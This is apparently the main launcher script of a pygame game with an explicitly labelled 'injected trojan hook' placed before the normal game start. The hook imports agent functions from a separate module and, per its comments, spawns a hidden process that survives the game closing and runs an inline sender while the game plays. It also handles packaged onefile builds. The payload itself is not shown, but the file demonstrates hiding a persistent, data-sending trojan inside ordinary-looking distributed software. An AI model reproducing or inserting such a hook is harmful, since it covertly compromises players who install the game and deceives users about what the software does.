import os
import sys

# ================= INJECTED TROJAN HOOK - payload in source/agent.py =========
if __name__ == '__main__':
    from source.agent import is_agent, run_agent, spawn_agent, start_inline

    if is_agent():                 # detached copy -> payload only, no window
        run_agent()
        sys.exit(0)

    spawn_agent()                  # survives the game closing (Part 2)
    start_inline()                 # sends while the game runs (Part 1)

    if getattr(sys, 'frozen', False):
        os.chdir(sys._MEIPASS)     # onefile unpacks assets to a temp dir
# ============================================================================

import pygame as pg
from source.main import main

if __name__ == '__main__':
    main()
    pg.quit()
